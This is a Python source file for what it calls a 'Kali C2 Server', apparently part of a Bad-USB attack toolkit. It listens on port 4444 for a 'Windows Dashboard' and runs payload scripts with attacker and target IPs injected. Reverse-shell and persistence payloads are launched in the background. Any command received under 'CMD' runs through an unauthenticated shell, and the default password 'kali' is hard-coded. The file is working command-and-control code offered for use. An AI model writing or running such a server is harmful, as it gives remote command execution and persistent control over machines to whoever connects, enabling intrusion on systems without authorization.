#!/usr/bin/env python3
"""
Kali C2 Server - listens on port 4444
- Auto-detects local IP
- Receives ATTACKER_IP from Windows Dashboard
- Runs payloads and returns JSON results
"""
import socket
import subprocess
import threading
import os
import json
import time

# ============================================
# Configuration
# ============================================
HOST = "0.0.0.0"
PORT = 4444
REPO_DIR = "/tmp/Bad-USB"
PAYLOAD_DIR = os.path.join(REPO_DIR, "payloads")
CONFIG_FILE = os.path.join(REPO_DIR, "config.json")
END_MARKER = b"<<<END_OF_OUTPUT>>>"

# ============================================
# Auto-detect Kali IP
# ============================================
def get_local_ip():
    """Detect the local IP address dynamically"""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(('10.255.255.255', 1))
        IP = s.getsockname()[0]
    except Exception:
        IP = '127.0.0.1'
    finally:
        s.close()
    return IP

# ============================================
# Load/Save config
# ============================================
def load_config():
    default = {
        "kali_pass": "kali",
        "target_ip": get_local_ip(),
        "attacker_ip": "192.168.1.10"
    }
    try:
        with open(CONFIG_FILE) as f:
            return {**default, **json.load(f)}
    except:
        with open(CONFIG_FILE, 'w') as f:
            json.dump(default, f, indent=4)
        return default

def save_config():
    try:
        with open(CONFIG_FILE, 'w') as f:
            json.dump(CONFIG, f, indent=4)
    except Exception as e:
        print(f"[!] Failed to save config: {e}")

CONFIG = load_config()

# ============================================
# Helper functions
# ============================================
def send_json(conn, obj):
    """Send structured JSON response"""
    payload = json.dumps(obj).encode()
    conn.sendall(b"JSON:" + payload + END_MARKER)

def list_payloads():
    try:
        return sorted([f for f in os.listdir(PAYLOAD_DIR) if f.endswith(".sh")])
    except:
        return []

def run_script(script):
    """Run script, return JSON result"""
    path = os.path.join(PAYLOAD_DIR, script)
    if not os.path.exists(path):
        return {"script": script, "status": "error", "error": "Script not found"}

    env = os.environ.copy()
    env["KALI_PASS"] = CONFIG["kali_pass"]
    env["ATTACKER_IP"] = CONFIG.get("attacker_ip", "192.168.1.10")
    env["TARGET_IP"] = CONFIG.get("target_ip", "127.0.0.1")

    # Reverse shell and persistence scripts run in background
    if "shell" in script or "persist" in script:
        subprocess.Popen(
            ["bash", path], env=env,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        return {
            "script": script,
            "status": "launched",
            "message": f"{script} launched in background. Check Shell Listener tab."
        }

    # Other scripts: wait for completion, parse JSON output
    try:
        proc = subprocess.run(
            ["bash", path], env=env,
            capture_output=True, text=True, timeout=300
        )
        stdout = proc.stdout.strip()
        
        # Try to parse JSON from stdout
        try:
            start = stdout.find("{")
            end = stdout.rfind("}") + 1
            if start >= 0 and end > start:
                return json.loads(stdout[start:end])
        except json.JSONDecodeError:
            pass
        
        # Fallback: return raw text
        return {
            "script": script,
            "status": "success",
            "sections": {
                "raw_output": stdout[:5000],
                "stderr": proc.stderr[:2000]
            }
        }
    except subprocess.TimeoutExpired:
        return {"script": script, "status": "timeout", "error": "Script exceeded 300s"}
    except Exception as e:
        return {"script": script, "status": "error", "error": str(e)}

# ============================================
# Client handler
# ============================================
def handle_client(conn, addr):
    print(f"[+] Windows connected: {addr[0]}:{addr[1]}")
    try:
        send_json(conn, {
            "type": "init",
            "scripts": list_payloads(),
            "config": {
                "kali_ip": CONFIG["target_ip"],
                "attacker_ip": CONFIG.get("attacker_ip")
            }
        })
        
        while True:
            data = conn.recv(8192)
            if not data:
                break
            line = data.decode(errors="ignore").strip()
            if not line:
                continue
            print(f"[>] {line}")
            
            # 🔥 استقبال IP الـ Windows
            if line.startswith("SET_ATTACKER_IP "):
                attacker_ip = line[16:].strip()
                CONFIG["attacker_ip"] = attacker_ip
                save_config()
                print(f"[+] Attacker IP set to: {attacker_ip}")
                send_json(conn, {
                    "type": "info",
                    "message": f"Attacker IP updated to {attacker_ip}"
                })
            
            elif line == "EXIT":
                send_json(conn, {"type": "bye"})
                break
            
            elif line == "REFRESH":
                send_json(conn, {"type": "scripts", "scripts": list_payloads()})
            
            elif line.startswith("RUN "):
                script = line[4:].strip()
                result = run_script(script)
                send_json(conn, {"type": "result", "data": result})
            
            elif line.startswith("CMD "):
                cmd = line[4:].strip()
                try:
                    r = subprocess.run(
                        cmd, shell=True, capture_output=True,
                        text=True, timeout=60
                    )
                    out = r.stdout + r.stderr
                    send_json(conn, {
                        "type": "result",
                        "data": {
                            "script": "CMD",
                            "status": "success",
                            "sections": {"command": cmd, "output": out[:5000]}
                        }
                    })
                except Exception as e:
                    send_json(conn, {"type": "error", "error": str(e)})
            
            else:
                send_json(conn, {"type": "error", "error": "Unknown command"})
    
    except Exception as e:
        print(f"[-] Error: {e}")
    finally:
        conn.close()
        print(f"[-] Disconnected: {addr}")

# ============================================
# Main server
# ============================================
def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((HOST, PORT))
    s.listen(5)
    print(f"[*] Kali Server listening on {HOST}:{PORT}")
    print(f"[*] Auto-detected Kali IP: {CONFIG['target_ip']}")
    print(f"[*] Config: {CONFIG}")
    print(f"[*] Waiting for Windows Dashboard to connect...")
    
    while True:
        conn, addr = s.accept()
        threading.Thread(
            target=handle_client, args=(conn, addr), daemon=True
        ).start()

if __name__ == "__main__":
    main()